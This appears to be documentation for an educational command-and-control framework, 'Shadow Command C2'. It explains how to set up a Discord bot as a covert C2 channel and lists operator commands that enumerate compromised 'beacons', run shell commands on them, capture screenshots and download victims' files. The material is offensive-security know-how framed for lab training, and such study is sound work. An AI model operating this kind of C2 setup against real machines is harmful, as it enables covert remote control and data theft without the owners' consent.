## Overview

Shadow Command C2 integrates with Discord to demonstrate alternative command and control channels using legitimate services. This feature shows how attackers might use popular platforms for C2 communications in educational scenarios.

## Discord Bot Setup

### Step 1: Create Discord Application

1. **Visit Discord Developer Portal**
   ```
   URL: https://discord.com/developers/applications
   ```

2. **Create New Application**
   ```
   Application Name: ShadowCommand-Lab-Bot
   Description: Educational C2 bot for cybersecurity learning
   ```

3. **Create Bot User**
   ```
   Navigate to "Bot" section
   Click "Add Bot"
   Copy the bot token (keep secure)
   ```

4. **Configure Bot Permissions**
   ```
   Required Permissions:
   ✓ Send Messages
   ✓ Read Message History  
   ✓ Use Slash Commands
   ✓ Add Reactions
   ✓ Embed Links
   ```

5. **Invite Bot to Server**
   ```
   Generate invite URL with permissions
   Add bot to your educational Discord server
   Note the Channel ID where bot will operate
   ```

### Step 2: Framework Configuration

```bash
# Configure Discord bot in C2 framework
discord_config <BOT_TOKEN> <CHANNEL_ID> [GUILD_ID]

# Example:
discord_config MTIzNDU2Nzg5MDEyMzQ1Njc4.GhIjKl.MnOpQrStUvWxYzAbCdEfGhIjKlMnOpQrStUv 987654321098765432 123456789012345678

# Enable Discord notifications
discord_on

# Test the integration
discord_test
```

## Discord Commands

### Server Management Commands (Prefix: `!`)

#### **`!help`** - Show Available Commands
```
Usage: !help
Purpose: Display complete command reference

Response:
🤖 ShadowCommand C2 - Discord Commands

📊 Server Management Commands (use ! prefix)
!help           Show this help message
!status         Show server status and active beacons  
!beacons        List all connected beacons with details
!uptime         Show C2 server uptime
!version        Show framework version information
```

#### **`!status`** - Server Status
```
Usage: !status
Purpose: Display current server status and statistics

Example Response:
**Server Status:**
• Active Beacons: 3
• Uptime: 2d 14h 35m
• Active Session: BEACON_001
• TLS Certificate: Valid
• Operator Connections: 2 active

**Connected Beacons:**
• BEACON_001 - 192.168.1.101 - student@TESTVM01 (Standard User) 🔒
• BEACON_002 - 192.168.1.102 - admin@LABVM02 (Administrator) 🔒
```

#### **`!beacons`** - List Active Beacons
```
Usage: !beacons
Purpose: Display detailed information about all connected beacons

Example Response:
**Active Beacons (2):**

**BEACON_001** 🔒
  └ 192.168.1.101:49312
  └ student@TESTVM01 👤 (Standard User)
  └ Windows 11 22H2

**BEACON_002** 🔒
  └ 192.168.1.102:34567
  └ admin@LABVM02 👑 (Administrator) 
  └ Windows 11 22H2
```

### Beacon Control Commands (Prefix: `!`)

#### **`!connect <id>`** - Connect to Beacon
```
Usage: !connect <beacon_id>
Purpose: Establish active session with specific beacon

Example:
!connect BEACON_001

Response:
Connected to beacon BEACON_001 (192.168.1.101)
```

#### **`!disconnect`** - Disconnect from Current Beacon
```
Usage: !disconnect
Purpose: Disconnect from currently active beacon session

Response:
Disconnected from current beacon session
```

#### **`!kill <id>`** - Terminate Beacon
```
Usage: !kill <beacon_id>
Purpose: Forcefully terminate beacon connection

Example:
!kill BEACON_001

Response:
💀 **Beacon terminated**: BEACON_001
**Target:** 192.168.1.101
The beacon connection has been forcefully closed.
```

### Operations Commands (Prefix: `!`)

#### **`!screenshot`** - Capture Screenshot
```
Usage: !screenshot
Purpose: Capture desktop screenshot from connected beacon
Requirements: Active beacon connection, Windows target, non-SYSTEM user

Example Response:
📸 Screenshot captured successfully
**Beacon:** BEACON_001
**Status:** Screenshot captured successfully
**Location:** Server downloads directory
```

#### **`!download <path>`** - Download File
```
Usage: !download <remote_path>
Purpose: Download file from connected beacon to C2 server

Example:
!download C:\Users\student\Desktop\document.pdf

Response:
📁 File download completed
**Beacon:** BEACON_001
**File:** document.pdf (2.5 MB)
**Status:** Download successful
**Location:** Server downloads directory
```

### Direct Beacon Commands (No Prefix)

Commands without `!` prefix are executed directly on the connected beacon:

```bash
# System information
whoami                    # Execute on connected beacon
hostname                  # Direct command execution  
systeminfo               # Sent to active beacon

# File system
pwd                      # Current directory on beacon
ls                       # List files on beacon
cd C:\temp               # Change directory on beacon
```

## Discord Configuration Files

### **`discord_config.txt`**
```ini
# Discord Bot Configuration for Educational Use
# Set enabled=true once you've configured your bot
enabled=true

# Bot token from Discord Developer Portal
token=YOUR_BOT_TOKEN_HERE

# Channel ID where notifications will be sent
channelid=YOUR_CHANNEL_ID_HERE

# Guild (Server) ID for slash commands
guildid=YOUR_GUILD_ID_HERE

# File format: key=value, one setting per line
# Restart the C2 server after editing this file
```

